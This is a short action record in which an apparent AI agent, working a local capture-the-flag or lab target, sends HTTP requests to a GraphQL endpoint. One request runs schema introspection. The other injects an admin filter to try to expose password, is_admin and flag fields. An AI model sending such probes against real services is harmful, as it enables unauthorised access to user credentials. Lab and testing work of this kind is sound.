# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"graphql_introspection","params":{"body":"{\"query\": \"query { __schema { queryType { name } types { name } } }\"}","content-type":"application/json","method":"POST","timeout":10,"url":"http://127.0.0.1:5003/api/users"},"reason":"探测 GraphQL introspection 是否开启并获取类型列表","tool_name":"do_http_request"},{"identifier":"probe_flag_field","params":{"body":"{\"query\": \"query { users(search: \\\"{\\\\\\\"is_admin\\\\\\\": true}\\\", options: \\\"{\\\\\\\"skip\\\\\\\": 0, \\\\\\\"limit\\\\\\\": 10}\\\") { username email password is_admin flag } }\"}","content-type":"application/json","method":"POST","timeout":10,"url":"http://127.0.0.1:5003/api/users"},"reason":"探测 User 类型是否暴露 password/is_admin/flag 字段","tool_name":"do_http_request"}],"identifier":"graphql_schema_probe"}
```

